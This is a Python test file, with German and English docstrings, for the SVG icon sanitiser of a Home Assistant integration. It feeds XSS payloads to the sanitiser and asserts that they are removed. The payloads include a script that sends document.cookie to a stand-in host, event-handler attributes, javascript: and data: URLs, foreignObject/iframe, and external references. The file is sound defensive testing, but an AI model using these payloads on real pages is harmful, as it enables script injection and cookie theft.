"""Was der Hub ausliefert, darf ein Renderer blind einsetzen.

Diese Zusage ist neu, und sie ist eine Antwort auf eine Frage, die ein
fremder Renderer-Entwickler gestellt hat: "Darf ich das Symbol eines
Providers einfach ins DOM setzen?" Solange die Antwort "vermutlich schon"
lautete, musste sie jeder Renderer selbst beantworten -- in JavaScript,
in Rust, in Kotlin, jeder mit eigenen Luecken.

Der Angreifer ist hier nicht der Provider. Der laeuft als Integration in
Home Assistant und haette ohnehin alles. Es ist das, was ein gutartiger
Provider unbeabsichtigt weiterreicht: ein Geraetename aus dem Netz, ein
Feld aus einer Cloud-Antwort, ein Herstellerstring aus einem Mesh, der in
einen Symbolsatz wandert.
"""

from __future__ import annotations

import json
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]

from custom_components.spatial_hub.svg import clean_icon_set, clean_svg

GOOD = '<svg viewBox="0 0 24 24"><path d="M4 4h16v16H4z" fill="#4caf50"/></svg>'


def test_an_ordinary_icon_comes_through_unharmed():
    """Die Haelfte, die dem Provider gehoert, bleibt seine.

    Ein Sieb, das auch das Gute zerreibt, wird abgeschaltet -- und dann
    ist niemandem geholfen.
    """
    cleaned = clean_svg(GOOD)
    assert "<svg" in cleaned
    assert 'd="M4 4h16v16H4z"' in cleaned
    assert 'fill="#4caf50"' in cleaned
    assert 'viewBox="0 0 24 24"' in cleaned.replace("viewbox", "viewBox")


def test_a_script_never_survives():
    markup = '<svg><script>fetch("https://elsewhere/" + document.cookie)</script>'\
             '<path d="M0 0h1v1H0z"/></svg>'
    cleaned = clean_svg(markup)
    assert "script" not in cleaned.lower()
    assert "fetch" not in cleaned
    # Und das Symbol bleibt trotzdem ein Symbol.
    assert 'd="M0 0h1v1H0z"' in cleaned


def test_an_event_handler_never_survives():
    """`onload` ist der Weg, der keinen eigenen Tag braucht."""
    for attribute in ("onload", "onclick", "onmouseover", "onerror"):
        cleaned = clean_svg(f'<svg {attribute}="alert(1)"><path d="M0 0"/></svg>')
        assert attribute not in cleaned.lower()
        assert "alert" not in cleaned


def test_nothing_is_fetched_from_outside():
    """Ein Abruf nach draussen verraet schon durch sein Stattfinden, dass
    dieses Haus dieses Panel gerade offen hat."""
    outside = [
        '<svg><image href="https://elsewhere/pixel.png"/><path d="M0 0"/></svg>',
        '<svg><use href="https://elsewhere/evil.svg#x"/><path d="M0 0"/></svg>',
        '<svg><path d="M0 0" fill="url(https://elsewhere/p.svg#g)"/></svg>',
        '<svg><foreignObject><iframe src="https://elsewhere"></iframe>'
        '</foreignObject><path d="M0 0"/></svg>',
    ]
    for markup in outside:
        cleaned = clean_svg(markup)
        assert "elsewhere" not in cleaned, markup
        assert "iframe" not in cleaned.lower()


def test_a_local_reference_is_still_allowed():
    """Ein Verlauf ist ein Verweis in dieselbe Zeichnung, kein Aufruf.

    Er faellt nicht mit heraus, sonst waere jedes Symbol mit einem
    Farbverlauf schwarz -- und die Regel, die alles Gute mitnimmt, wird
    zur Regel, die niemand einschaltet.
    """
    markup = (
        '<svg><defs><linearGradient id="g"><stop offset="0" stop-color="#fff"/>'
        '</linearGradient></defs><path d="M0 0" fill="url(#g)"/></svg>'
    )
    cleaned = clean_svg(markup)
    assert 'fill="url(#g)"' in cleaned
    assert "linearGradient" in cleaned or "lineargradient" in cleaned


def test_a_javascript_url_is_not_a_colour():
    for value in ("javascript:alert(1)", "data:text/html,<script>x</script>"):
        cleaned = clean_svg(f'<svg><path d="M0 0" fill="{value}"/></svg>')
        assert "javascript" not in cleaned.lower()
        assert "script" not in cleaned.lower()


def test_a_style_attribute_does_not_get_a_second_door():
    """`style` traegt `url(...)` noch einmal, nur in einer anderen
    Sprache -- und die will hier niemand parsen."""
    cleaned = clean_svg(
        '<svg><path d="M0 0" style="background:url(https://elsewhere)"/></svg>'
    )
    assert "style" not in cleaned.lower()
    assert "elsewhere" not in cleaned


def test_what_is_not_an_icon_becomes_nothing():
    """Nichts ist eine gueltige Antwort: der Aufrufer faellt dann auf das
    MDI-Icon zurueck, das der Node ohnehin nennt."""
    assert clean_svg(None) == ""
    assert clean_svg("") == ""
    assert clean_svg("   ") == ""
    assert clean_svg("<p>kein Symbol</p>") == ""
    assert clean_svg({"svg": GOOD}) == ""
    # Und ein halbes Megabyte ist kein Symbol, sondern eine Leitung.
    assert clean_svg("<svg>" + "<path d='M0 0'/>" * 5000 + "</svg>") == ""


def test_a_whole_icon_set_goes_through_the_same_sieve():
    found = clean_icon_set({
        "mdi:lan-connect": {"svg": GOOD, "default_color": "#4caf50"},
        "mdi:evil": {"svg": '<svg onload="alert(1)"><path d="M0 0"/></svg>'},
        "mdi:nothing": {"svg": "<p>nope</p>"},
        "mdi:wrong-shape": "not a dict",
    })
    assert set(found) == {"mdi:lan-connect", "mdi:evil"}
    assert found["mdi:lan-connect"]["default_color"] == "#4caf50"
    assert "onload" not in found["mdi:evil"]["svg"].lower()
    # Was gar nichts uebrig laesst, taucht nicht als leerer Eintrag auf.
    assert "mdi:nothing" not in found


def test_a_colour_cannot_open_a_bracket():
    """Sie landet in einem Stylesheet, also darf sie dort nichts oeffnen."""
    found = clean_icon_set({
        "a": {"svg": GOOD, "default_color": "red; background:url(https://elsewhere)"},
        "b": {"svg": GOOD, "default_color": "#4caf50"},
    })
    assert "default_color" not in found["a"], "eine Farbe mit Semikolon ist keine"
    assert found["b"]["default_color"] == "#4caf50"


def test_the_promise_holds_at_the_registry_door():
    """Nicht die Funktion allein zaehlt, sondern dass sie im Weg steht.

    Ein Sieb, an dem die Daten vorbeilaufen, ist kein Sieb.
    """
    from custom_components.spatial_hub.registry import Provider

    provider = Provider.from_registration(
        {
            "provider_id": "acme",
            "name": "Acme",
            "api_version": 1,
            "data": lambda: {},
            "icon_set": {
                "mdi:router": {
                    "svg": '<svg onload="alert(1)"><script>x</script>'
                           '<path d="M0 0h1v1H0z"/></svg>',
                },
            },
        }
    )
    svg = provider.icon_set["mdi:router"]["svg"]
    assert "onload" not in svg.lower()
    assert "script" not in svg.lower()
    assert 'd="M0 0h1v1H0z"' in svg, "und das Symbol ist noch da"


def test_svg_names_keep_their_capital_letters():
    """SVG unterscheidet Gross- und Kleinschreibung, `HTMLParser` nicht.

    Das Sieb baut das Symbol neu auf und schrieb dabei alles klein --
    `viewbox` statt `viewBox`, `<lineargradient>` statt
    `<linearGradient>`. Ein Browser repariert beides beim Einsetzen per
    `innerHTML`, weshalb es dem eingebauten Renderer nie aufgefallen
    ist. Ein Renderer, der dasselbe Symbol als XML liest, bekommt ein
    Symbol ohne `viewBox` und einen Verlauf, den es nicht gibt.
    """
    from custom_components.spatial_hub.svg import clean_svg

    cleaned = clean_svg(
        '<svg viewbox="0 0 24 24" preserveaspectratio="xMidYMid meet">'
        '<defs><lineargradient id="a" gradientunits="userSpaceOnUse">'
        '<stop offset="0" stop-color="#fff"/></lineargradient>'
        '<clippath id="c"><rect width="4" height="4"/></clippath></defs>'
        '<rect fill="url(#a)" clip-path="url(#c)" width="4" height="4"/></svg>'
    )
    assert 'viewBox="0 0 24 24"' in cleaned
    assert "preserveAspectRatio=" in cleaned
    assert "<linearGradient " in cleaned
    assert "</linearGradient>" in cleaned
    assert "<clipPath " in cleaned
    assert "lineargradient" not in cleaned
    assert "viewbox=" not in cleaned


def test_a_cleaned_icon_is_well_formed_xml():
    """Der Test, der den Fehler ueberhaupt erst sichtbar macht.

    Ein Browser verzeiht fast alles. Der Vertrag sagt aber zu, dass ein
    Renderer in Rust, als App oder als WebGL-Szene gebaut werden darf --
    und ein XML-Parser verzeiht nichts.
    """
    import xml.etree.ElementTree as ElementTree

    from custom_components.spatial_hub.svg import clean_svg

    for markup in (
        '<svg viewbox="0 0 24 24"><path d="M0 0h1v1H0z"/></svg>',
        '<svg><title>Lampe</title><circle cx="1" cy="1" r="1"/></svg>',
        '<svg viewbox="0 0 24 24"><g transform="translate(1,2)">'
        '<polyline points="0,0 1,1"/></g></svg>',
    ):
        cleaned = clean_svg(markup)
        # Der Namensraum fehlt absichtlich im gespeicherten Schnipsel --
        # er wird beim Einsetzen geerbt. Fuer die Pruefung wird er
        # ergaenzt, damit ein blosses `xmlns` nicht als Fehler zaehlt.
        ElementTree.fromstring(
            cleaned.replace("<svg", '<svg xmlns="http://www.w3.org/2000/svg"', 1)
        )


def test_every_icon_the_demo_house_ships_is_xml():
    """Und das gilt fuer das Haus, an dem alle fremden Renderer messen."""
    import subprocess
    import sys
    import xml.etree.ElementTree as ElementTree

    out = subprocess.run(
        [sys.executable, str(ROOT / "tools" / "demo_house.py")],
        capture_output=True, check=True,
    )
    model = json.loads(out.stdout)
    icons = [
        entry["svg"]
        for icon_set in (model.get("icon_sets") or {}).values()
        for entry in icon_set.values()
        if entry.get("svg")
    ]
    assert icons, "das Demo-Haus liefert keine eigenen Symbole mehr"
    for svg in icons:
        assert "viewbox=" not in svg
        ElementTree.fromstring(
            svg.replace("<svg", '<svg xmlns="http://www.w3.org/2000/svg"', 1)
        )


def test_the_sieve_holds_against_the_payloads_two_attackers_wrote():
    """Both adversarial runs listed the sieve as a suspected weakness.

    Neither could check it -- they had the specification, not the code, and
    the specification only promises that "nur Zeichnendes" survives without
    naming the list. So they guessed at the classics. These are their
    payloads verbatim, and nothing executable comes through any of them:
    the sieve rebuilds what it recognises instead of cutting out what it
    fears, so an unknown element has no path to the far side at all.
    """
    payloads = [
        '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">'
        '<script>alert(2)</script><circle r="10"/></svg>',
        '<svg><a href="javascript:alert(1)"><circle r="10"/></a></svg>',
        '<svg><foreignObject width="100" height="100"><body>'
        "<script>alert(3)</script></body></foreignObject></svg>",
        '<svg><circle r="10" onclick="alert(4)" onmouseover="alert(5)"/></svg>',
        '<svg><image href="data:text/html,<script>alert(6)</script>" '
        'width="10" height="10"/></svg>',
        '<svg onload="alert(1)"><script>alert(2)</script><use href="#x"/>'
        '<foreignObject><p>x</p></foreignObject>'
        '<path d="M0 0h10v10z"/></svg>',
    ]

    for payload in payloads:
        cleaned = clean_icon_set({"x": {"svg": payload}}).get("x", {}).get("svg", "")
        for forbidden in ("script", "onload", "onclick", "onmouseover",
                          "javascript:", "foreignObject", "<use", "<image", "href"):
            assert forbidden not in cleaned, f"{forbidden!r} survived: {cleaned!r}"

    # And the drawing itself is still there -- a sieve that keeps nothing
    # would pass the loop above without being worth anything.
    assert "<path" in clean_icon_set(
        {"x": {"svg": payloads[-1]}}
    )["x"]["svg"]
